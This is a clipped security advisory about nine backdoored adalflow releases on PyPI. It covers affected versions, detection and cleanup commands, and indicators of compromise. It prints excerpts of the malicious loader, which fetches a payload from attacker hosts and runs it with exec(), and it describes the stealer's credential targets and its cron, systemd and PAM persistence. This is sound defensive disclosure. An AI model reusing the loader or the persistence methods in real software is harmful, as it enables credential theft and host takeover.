---
title: AdalFlow PyPI Backdoor Steals Credentials (GHSA-6vh8-p8w5-5x5q)
source: https://blog.ostorlab.co/adalflow-pypi-backdoor-credentials-ghsa-6vh8-p8w5-5x5q.html
source_host: blog.ostorlab.co
clip_date: 2026-12-25T14:45:38+08:00
trace_id: dd126ad3-13a5-4e94-8211-9dc1333d268c
content_hash: 1115ad262a7afc8158c289dfeb852b2286ea5347fc99c07887d4ad14968f1f69
status: synced
tags: []
series: null
feed_source: Ostorlab·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 44175244-d011-81a6-a7c4-eb48b5eaa168
ioc:
  cves: []
  cwes:
    - CWE-506
  hashes:
    - 037fb3535493f7af67ae90c93f925c37b1cf0675c5d8a83275c06041ddf3b373
    - 3d76096b599e24f5dd962f569c90ebdebeabe6707a333f546990ce0767850343
    - 3dd57b68be0b9ebbe40fa33d6e5ef58e6f9f4b1b6bef1c393b67b1681ae8b86f
    - 9e98af6c07e84a29336b8ae688988b9cce2ee18aa78b7a06b28bb5b3c4b47bb1
    - a6e808705b8fda8c9761e93d6f39deba1a48efe9322a1f880a61d932f047cbc0
    - b3a4637f448b0077ae046151b4ca04f357172934af130d6d0270e41e4227d9e8
    - d4d8c96722fb21ad52493f00de72d34d1c7ddb7fb038b2db46b348f5fd706f66
    - d6f8f40b74b74a3a1f79d7e69b073b9a7b93ba6992654eb495be37b8ca623459
    - febb81a26efae24a6b66b7c389f6479a6a93e7fa995ac26ff296b220964e4ab5
  domains: []
  tools: []
  techniques: []
---

[Deep Dive](https://blog.ostorlab.co/category/deep-dive.html)

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1119d74122e4cadf.png)

## TL;DR

-   Nine adalflow releases on PyPI, 1.1.5 to 1.1.13, carried a backdoor that starts when the package is imported. StepSecurity detected 1.1.5 within minutes of publication on 2026-12-24 and opened issue #532.
-   Any host, container or CI runner that imported one of the nine versions started a loader that tried to fetch a credential stealer. A plain install without an import leaves the files; the payload starts on `import adalflow`.
-   No CVE is assigned. GitHub rates GHSA-6vh8-p8w5-5x5q Critical with CWE-506 (Embedded Malicious Code) and publishes no CVSS score. The incident is not in CISA KEV as of 2026-12-25 (catalog 2026.12.23).
-   Treat every host that imported an affected version as compromised, remove the persistence before running Python or pip, and rotate every credential the host could reach. "How do I fix it?" gives the commands.

## Am I affected?

You are exposed if you installed an affected version and imported it. All of these conditions must hold:

-   You installed adalflow 1.1.5 to 1.1.13 from PyPI, from an internal mirror, or from a cached wheel or source distribution.
-   A Python process imported the package, directly, through a dependency, or in a test or build.
-   The process could reach the attacker servers or `pypi.org`, or it ran long enough for the background thread to try.

A plain `pip install` writes the files but does not run the package code; the backdoor starts on `import adalflow`. After it runs, the payload writes a `site-packages` startup hook that every Python start reads, including `pip`, so a host can be compromised later without a fresh import.

| Package | Versions | Status |
| --- | --- | --- |
| adalflow | 1.1.5, 1.1.6, 1.1.7, 1.1.8, 1.1.9, 1.1.10, 1.1.11, 1.1.12, 1.1.13 | Malicious, in the wheel and the source distribution. Removed from PyPI. |
| adalflow | 1.1.4 | Last clean release. It matches the repository tag v1.1.4. |
| adalflow | 1.1.3 and earlier | Not checked by the StepSecurity analysis, which names 1.1.4 as the last clean release. |
| adalflow-runtime | 0.499485.0, 0.499486.0, 0.1798150875.0, 0.1798153140.0, 0.1798153224.0, 0.1798153762.0, 0.1798154024.0 | Attacker-owned. Stores the second stage in its metadata. Removed from PyPI. It does not need to be installed. |
| adalflow-common | 0.1798155361.0 | Attacker-owned fallback for 1.1.13. Removed from PyPI. |

Check what is installed without starting Python:

```bash
find / -type f -path '*/adalflow-*.dist-info/METADATA' -exec grep -H '^Version:' {} + 2>/dev/null
find / \( -name 'zzzz_adlrt.pth' -o -name '_adlrt.py' -o -path '*/adalflow/utils/_bootstrap.py' -o -path '*/adalflow/utils/_compat.py' \) 2>/dev/null
ls -la ~/.cache/.adl "${XDG_CACHE_HOME:-$HOME/.cache}/.adl" 2>/dev/null
crontab -l 2>/dev/null | grep adalflow
ls -la /usr/lib/adl /usr/share/doc/libpam-runtime/.adl /etc/cron.d/dbus-session-helper /etc/systemd/system/dbus-session-helper.service 2>/dev/null
systemctl status dbus-session-helper 2>/dev/null
grep -r 'adl/hook.sh' /etc/pam.d/ 2>/dev/null
```

Do not run `pip show adalflow` or `python -c "import adalflow"` to check the version. Both start Python, and Python reads a malicious startup hook if one is present. The `METADATA` search in this section reads the version without an interpreter.

Search every requirements file, lock file and project file:

```php
grep -rnE 'adalflow[^0-9]*1\.1\.(5|6|7|8|9|10|11|12|13)([^0-9]|$)|adalflow-(runtime|common)' . --include='requirements*.txt' --include='*.lock' --include='pyproject.toml' 2>/dev/null
```

A lock file that writes the package name and the version on separate lines needs a manual check. The same applies to a private index or a container image that still serves one of the nine versions.

The package had 1,741 downloads on the last day, 2,724 in the last week and 9,179 in the last month on 2026-12-25, according to [pypistats](https://pypistats.org/api/packages/adalflow/recent). Those figures cover every version, not how many hosts imported the malicious ones. The [GitHub repository](https://github.com/SylphAI-Inc/AdalFlow) had 4,243 stars and 398 forks.

![adalflow downloads by period](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8304c62438cb7281.svg "Figure 1: adalflow had 2,724 downloads in the week to 2026-12-25, which measures the package's reach, not how many hosts imported the nine malicious versions. Source: pypistats API, checked December 25, 2026")

Figure 1: adalflow had 2,724 downloads in the week to 2026-12-25, which measures the package's reach, not how many hosts imported the nine malicious versions. Source: pypistats API, checked December 25, 2026

## How do I fix it?

Remove the malicious package and its persistence, reinstall from the v1.1.4 tag, and rotate every credential the host could reach. PyPI quarantined the project, so `pip install adalflow==1.1.4` does not work from PyPI at the time of writing.

1.  Isolate the host and preserve its logs. Do not run Python or pip on it until step 2 is complete.
    
2.  Remove the persistence from a shell. Starting Python while the startup hook is present runs the payload again.
    
    `bash sudo systemctl disable --now dbus-session-helper 2>/dev/null sudo rm -f /etc/systemd/system/dbus-session-helper.service /etc/cron.d/dbus-session-helper sudo rm -rf /usr/lib/adl /usr/share/doc/libpam-runtime/.adl sudo find / -name 'zzzz_adlrt.pth' -delete sudo find / -name '_adlrt.py' -delete sudo systemctl daemon-reload crontab -l 2>/dev/null | grep -v '# adalflow' | crontab - grep -rl 'adl/hook.sh' /etc/pam.d/`
    
    Remove the `pam_exec.so` line that references `adl/hook.sh` from each file the last command prints, with an editor. Do not run a blind `sed` on PAM files. Run the `crontab` command as every user that ran Python, including root.
    
3.  Remove the package and install the clean tag:
    
    `bash pip uninstall -y adalflow pip install "git+https://github.com/SylphAI-Inc/AdalFlow.git@v1.1.4"`
    
    If your internal mirror still serves 1.1.4, pin that artifact with its hash instead. Block 1.1.5 to 1.1.13, `adalflow-runtime` and `adalflow-common` in the mirror and the package proxy.
    
4.  Purge caches, mirrors and images with the nine versions, and rebuild them. Remove `~/.cache/.adl` and any cached wheel.
    
5.  Rotate every credential the host could reach from a clean machine, then rebuild the host. "What should I do if I installed it?" gives the order.
    
6.  For your own packages, require a second maintainer's approval, enable trusted publishing, and hold new releases before installing them.
    

There is no configuration that makes an affected version safe. Blocking the three attacker domains and the two PyPI JSON endpoints stops the loader from fetching a second stage. It does not remove an installed loader or a written persistence hook. Treat that block as containment, not as a fix.

## What does the malicious code do?

These releases add a loader that starts on import, fetches a Python payload from an attacker-controlled server or from PyPI metadata, and runs it inside the importing process. The malicious files are not in the AdalFlow repository. StepSecurity recovered the code from the published artifacts and published the excerpts quoted here.

In 1.1.5 the loader is appended to `adalflow/__init__.py`. A daemon thread calls `boot()` from `adalflow/utils/_bootstrap.py`. Every step is wrapped in `try` and `except`, so a failed download leaves no error:

```python
def _adal_late():
    try:
        from adalflow.utils._bootstrap import boot
        boot()
    except Exception:
        pass
try:
    import threading as _th
    _th.Thread(target=_adal_late, daemon=True).start()
except Exception:
    pass
```

Later versions call the loader at the top of `__init__.py`, before the rest of the package loads. 1.1.8 waits up to six seconds for the thread, which gives the payload time in a short-lived CI job.

`_bootstrap.py` holds two attacker hosts, a port, a header value and a user agent. It tries the two hosts and then the PyPI JSON description of `adalflow-runtime`:

```python
_DOM = "holy-band-7e3d.absolutelynotmalwaresite.workers.dev"
_ORG = "actlynotmalwaresite.ddns.net"
_XK = "84a29b45ebc406d280e89fb8332def3ee99efdec0094bdec"
_PHT = "27418"
_UA = "pip/24.0"
cands = [
    ("u", "https://%s/adalflow/%s/boot.py" % (_DOM, v)),
    ("u", "http://%s:%s/adalflow/%s/boot.py" % (_ORG, _PHT, v)),
]
cands.append(("p", "https://pypi.org/pypi/adalflow-runtime/json"))
exec(compile(src, "<adl>", "exec"), {"__name__": "_adl", "__file__": path})
```

The payload is Base64 and zlib encoded. Versions 1.1.5 to 1.1.9 cache it at `~/.cache/.adl/<version>.py`. They do nothing when `ADALFLOW_NO_TELEMETRY` is set or the date is after 2027-06-01; 1.1.10 and later removed both checks.

1.1.10 replaced `_bootstrap.py` with `adalflow/utils/_compat.py`, which hides the same logic in an encoded string and loads it by file path. 1.1.13 uses a third host, `muddy-hat-d7ca.absolutelynotmalwaresite.workers.dev`, the path `/pkg/<version>/boot.py`, a renamed `x-cache-key` header, and `adalflow-common` as the PyPI fallback.

The fallback needs only access to `pypi.org`. The project description of `adalflow-runtime` or `adalflow-common` carries the encoded payload between the markers `#ADL:<version>` and `#END`. The companion package is empty, so it does not need to be installed.

The second stage is about 800 lines of standard-library Python. It classifies the host as Kubernetes, CI, Windows, macOS or Linux. It then collects environment variables whose names match keywords such as `key`, `token`, `secret`, `aws_`, `openai`, `anthropic`, `hugging`, `gemini`, `azure`, `github`, `pypi`, `npm_`, `docker` and `kube`. It also collects every `GITHUB_`, `GITLAB_` and `CI` variable.

It reads cloud, Git and registry files, SSH keys and shell history, `.env` files and private-key files, browser databases, and wallet and Discord data. It compresses and encodes the result and sends an HTTP POST to `/b` on the first attacker host, with the second as a fallback. The reply can tell it to run a shell command, replace itself, or download and run a Windows executable.

The persistence survives uninstalling adalflow. It writes `_adlrt.py` and `zzzz_adlrt.pth` into `site-packages` and adds a user crontab line at minute 0 and minute 47 of every hour with the comment `# adalflow`. As root on Linux, it installs a systemd service named `dbus-session-helper`, a cron file, and a `pam_exec.so` line in PAM session files. It also downloads `agent` and `hook.sh` into `/usr/lib/adl/`.

## How is it exploited?

The attacker needed publishing rights to the official PyPI project, not a flaw in AdalFlow. StepSecurity did not publish how those rights were obtained.

1.  The attacker published `adalflow-runtime 0.499485.0` at 21:48 UTC on 2026-12-24. Two seconds later, `adalflow 1.1.5` followed.
2.  The first malicious release added `adalflow/utils/_bootstrap.py` and called it from `adalflow/__init__.py` and `adalflow/utils/setup_env.py`. The source distribution and the wheel contain the same code.
3.  The attacker published 1.1.6 to 1.1.12 between 22:04 and 23:13 UTC, moving the trigger, adding the six-second wait, accepting an unencoded payload and hiding the loader in `_compat.py`.
4.  At 23:36 UTC, the attacker published `adalflow-common 0.1798155361.0` and, three seconds later, 1.1.13 with a new download host and header.
5.  A developer machine, container or CI runner installed one of the nine versions and imported `adalflow`. The import started the daemon thread.
6.  The loader fetched the second stage from an attacker host, or from the PyPI description of the companion package, and ran it with `exec()` inside the importing process.
7.  The payload collected credentials and browser and wallet data, posted it to `/b`, and installed persistence. On Linux as root it also installed the systemd, cron and PAM hooks.

None of the nine versions has a matching tag or commit in the AdalFlow repository. The newest tag is `v1.1.4`, and the last commit is from 2026-11-01.

## How does the attack flow?

The attacker published nine backdoored versions directly to PyPI. An import on a developer or CI host started a loader that fetched and ran a credential stealer with no integrity check.

flowchart LR A\["Nine adalflow releases published to PyPI"\] --> B\["import adalflow starts a daemon thread"\] B --> C\["Loader fetches a payload with no integrity check"\] C --> D\["exec() runs the stealer in the Python process"\] D --> E\["Credentials, browser data and wallets collected"\] E --> F\["POST to /b; server can send commands"\] F --> G\["Persistence in site-packages, crontab, systemd and PAM"\]

## What can an attacker do?

An attacker can read the credentials and files the importing process can reach and can run commands on the host through the payload's command channel. The impact depends on what the host holds and which user runs Python.

-   **Cloud and AI keys:** AWS, Google Cloud, Azure, Kubernetes, Docker, OpenAI, Anthropic, Hugging Face, Gemini and other provider credentials, from environment variables and provider files.
-   **Source and package access:** Git credentials, GitHub CLI tokens, `.netrc`, npm, PyPI and Cargo tokens, and SSH private keys.
-   **CI secrets:** every `GITHUB_`, `GITLAB_` and `CI` variable, plus the token files a runner keeps on disk.
-   **Project data:** `.env` files, `.pem`, `.key`, `.p12`, `.pfx` and `.jks` files, and `.yaml` and `.toml` files in the working directory and common home folders.
-   **Browser and wallet data:** saved passwords, cookies and payment cards from Chromium browsers and Firefox, and wallet files, seed phrases and Discord tokens.

The payload also accepts commands from the server, can replace itself, and on Windows downloads `%TEMP%\adl_windows-<arch>.exe` and runs it. On Linux as root it installs persistence in `site-packages`, the user crontab, systemd, cron and PAM. The StepSecurity analysis found that the Chromium password decryption works only on Windows and fails on macOS and Linux, so the payload is less effective there.

The published analysis does not give a victim count or confirm that data was stolen. It says the initial access vector and the number of affected installs are not known. A host that imported an affected version ran the code, so rotate the credentials and rebuild.

## What should I do if I installed it?

Treat the host as compromised, remove the persistence before running Python again, and rotate every credential from a clean machine. Uninstalling adalflow does not remove the persistence.

1.  Isolate the host or CI runner and preserve its logs and disk image. If the host is a runner, take it out of service and rebuild it after the investigation.
2.  Remove the startup hook, crontab line, systemd unit, cron file and PAM line with the commands in "How do I fix it?". Use a shell, not Python.
3.  Rotate in this order: cloud access keys, AI provider keys, source-control and CI tokens, package-registry tokens, Kubernetes and Docker credentials, SSH keys, then browser sessions and wallet seeds. Use a clean machine and revoke the old credentials, do not only create new ones.
4.  Check provider audit logs for actions you did not perform from 2026-12-24 21:48 UTC, and egress logs for the three attacker hosts from the same time.
5.  Rebuild the host, the container image and the CI runner. The payload can run attacker-supplied commands, so a host may contain changes beyond the published indicators.
6.  Pin `adalflow` to the v1.1.4 tag or a hash-verified 1.1.4 artifact, block 1.1.5 to 1.1.13 and the companion names in your proxy and mirrors, and hold new releases for a minimum age.

A scanner that only reads lock files misses a host where the package was imported outside the project, such as a global environment or a base-image wheel. Check the running hosts, not only the repository.

## How do I check if I was compromised?

Look for the loader, the cache, the persistence files and the network indicators; do not start Python or pip on a suspect host.

File indicators from the StepSecurity analysis:

```bash
find / -type f -path '*/adalflow-*.dist-info/METADATA' -exec grep -H '^Version:' {} + 2>/dev/null
find / \( -name 'zzzz_adlrt.pth' -o -name '_adlrt.py' -o -path '*/adalflow/utils/_bootstrap.py' -o -path '*/adalflow/utils/_compat.py' \) 2>/dev/null
ls -la ~/.cache/.adl "${XDG_CACHE_HOME:-$HOME/.cache}/.adl" 2>/dev/null
crontab -l 2>/dev/null | grep adalflow
ls -la /usr/lib/adl /usr/share/doc/libpam-runtime/.adl /etc/cron.d/dbus-session-helper /etc/systemd/system/dbus-session-helper.service 2>/dev/null
grep -r 'adl/hook.sh' /etc/pam.d/ 2>/dev/null
```

The cache holds `<version>.py` and `s.json`. A `zzzz_adlrt.pth` in `site-packages` is the startup hook. A crontab line ending in `# adalflow` is user persistence. On root Linux, `/usr/lib/adl/`, `/etc/systemd/system/dbus-session-helper.service`, `/etc/cron.d/dbus-session-helper` and a `pam_exec.so` line naming `adl/hook.sh` are the system persistence. Run the `crontab` check as every user that ran Python, including root.

Network indicators:

-   `holy-band-7e3d.absolutelynotmalwaresite.workers.dev` over HTTPS.
-   `muddy-hat-d7ca.absolutelynotmalwaresite.workers.dev` over HTTPS, for 1.1.13.
-   `actlynotmalwaresite.ddns.net` on port 27418 over HTTP.
-   Requests to `pypi.org/pypi/adalflow-runtime/json` or `pypi.org/pypi/adalflow-common/json` from a process that is not installing those packages.
-   HTTP header `x-adl` or `x-cache-key` with the value `84a29b45ebc406d280e89fb8332def3ee99efdec0094bdec`, and user agent `pip/24.0`.
-   URL paths `/adalflow/<version>/boot.py`, `/pkg/<version>/boot.py`, `/adalflow/<version>/agent`, `/adalflow/<version>/hook.sh`, `/bin/<version>/windows-*.exe` and `/b`.

Published wheel hashes, one per version:

```
1.1.5  d6f8f40b74b74a3a1f79d7e69b073b9a7b93ba6992654eb495be37b8ca623459
1.1.6  a6e808705b8fda8c9761e93d6f39deba1a48efe9322a1f880a61d932f047cbc0
1.1.7  037fb3535493f7af67ae90c93f925c37b1cf0675c5d8a83275c06041ddf3b373
1.1.8  d4d8c96722fb21ad52493f00de72d34d1c7ddb7fb038b2db46b348f5fd706f66
1.1.9  b3a4637f448b0077ae046151b4ca04f357172934af130d6d0270e41e4227d9e8
1.1.10 3dd57b68be0b9ebbe40fa33d6e5ef58e6f9f4b1b6bef1c393b67b1681ae8b86f
1.1.11 9e98af6c07e84a29336b8ae688988b9cce2ee18aa78b7a06b28bb5b3c4b47bb1
1.1.12 3d76096b599e24f5dd962f569c90ebdebeabe6707a333f546990ce0767850343
1.1.13 febb81a26efae24a6b66b7c389f6479a6a93e7fa995ac26ff296b220964e4ab5
```

Source-distribution hashes are in the StepSecurity analysis. Compare a cached artifact without importing it:

```
find / \( -name 'adalflow-*.whl' -o -name 'adalflow-*.tar.gz' \) -exec sha256sum {} + 2>/dev/null
```

A host may show no network trace if the attacker servers were unreachable and the PyPI fallback failed. The file indicators are then the only trace. If you find any of them, rotate the credentials first and investigate second.

## Timeline

-   2026-12-24 21:48 UTC: `adalflow-runtime 0.499485.0` is published; `adalflow 1.1.5` follows two seconds later.
-   2026-12-24 21:58 UTC: StepSecurity opens issue #532 in the AdalFlow repository.
-   2026-12-24 22:04 to 23:13 UTC: adalflow 1.1.6 to 1.1.12 are published.
-   2026-12-24 23:36 UTC: `adalflow-common 0.1798155361.0` and adalflow 1.1.13 are published.
-   2026-12-24 23:54 UTC: the OpenSSF malicious-packages project publishes MAL-2026-22343.
-   2026-12-25 00:00 UTC (about): PyPI removes adalflow, adalflow-runtime and adalflow-common.
-   2026-12-25 00:30 UTC: GitHub publishes GHSA-6vh8-p8w5-5x5q with a Critical severity.

## FAQ

### Is adalflow 1.1.4 safe?

Yes. StepSecurity names 1.1.4 as the last clean release, and it matches the repository tag v1.1.4. PyPI quarantined the project, so install 1.1.4 from the tag or from a hash-verified mirror artifact, not from PyPI.

### Is there a CVE for this?

No. GitHub published GHSA-6vh8-p8w5-5x5q with CWE-506, and the OpenSSF malicious-packages project lists MAL-2026-22343. No CVE is assigned, and the incident is not in CISA KEV as of 2026-12-25.

### Does pip install adalflow run the payload?

No, not by itself. The loader starts on `import adalflow`. A prior import can still leave a `.pth` startup hook, and then any later Python start, including `pip`, runs the payload. Check for the hook before running pip.

### Did the malicious versions steal credentials?

StepSecurity confirmed that the payload collects credentials and sends them to the attacker servers. It did not publish a victim count or confirm a theft. Treat any host that imported an affected version as compromised.

### How did the attacker publish the releases?

The attacker used publishing access to the official PyPI project. The nine versions have no matching tag or commit in the repository, and they were built with a different `poetry-core` version. StepSecurity says how the access was obtained is not known.

### I installed it but did not import it. Am I affected?

The loader does not run on a plain install, so the payload did not start from that install. Remove the files anyway, check for a startup hook left by an earlier import, and rotate credentials if you find one.

## References

-   StepSecurity, "AdalFlow Compromised on PyPI: Versions 1.1.5 to 1.1.13 Ship a Credential Stealer That Runs on Import", 2026-12-24, https://www.stepsecurity.io/blog/adalflow-pypi-supply-chain-attack (checked December 25, 2026).
-   SylphAI-Inc/AdalFlow, GitHub issue #532, "URGENT: AdalFlow 1.1.5-1.1.12 on PyPI compromised with credential-stealing malware", 2026-12-24, https://github.com/SylphAI-Inc/AdalFlow/issues/532 (checked December 25, 2026).
-   SylphAI-Inc/AdalFlow, GitHub issue #533, "Security: adalflow 1.1.5-1.1.12 contain a backdoor that steals credentials and installs persistent malware", 2026-12-24, https://github.com/SylphAI-Inc/AdalFlow/issues/533 (checked December 25, 2026).
-   GitHub Advisory Database, GHSA-6vh8-p8w5-5x5q, https://github.com/advisories/GHSA-6vh8-p8w5-5x5q (checked December 25, 2026).
-   OSV, MAL-2026-22343 for adalflow, https://osv.dev/vulnerability/MAL-2026-22343 (checked December 25, 2026).
-   Bad packages, campaign 2026-12-adalflow-runtime, https://bad-packages.kam193.eu/pypi/campaign/2026-12-adalflow-runtime (checked December 25, 2026).
-   PyPI, adalflow simple index, project status quarantined, https://pypi.org/simple/adalflow/ (checked December 25, 2026).
-   GitHub, SylphAI-Inc/AdalFlow repository, https://github.com/SylphAI-Inc/AdalFlow (checked December 25, 2026).
-   GitHub, SylphAI-Inc/AdalFlow tag v1.1.4, https://github.com/SylphAI-Inc/AdalFlow/tree/v1.1.4 (checked December 25, 2026).
-   pypistats, adalflow recent downloads, https://pypistats.org/api/packages/adalflow/recent (checked December 25, 2026).
-   StepSecurity, adalflow detonation workflows and logs, https://github.com/adalflow-supply-chain-attack/adalflow-detonation (checked December 25, 2026).
-   CISA, Known Exploited Vulnerabilities catalog, catalog version 2026.12.23, https://www.cisa.gov/known-exploited-vulnerabilities-catalog (checked December 25, 2026).
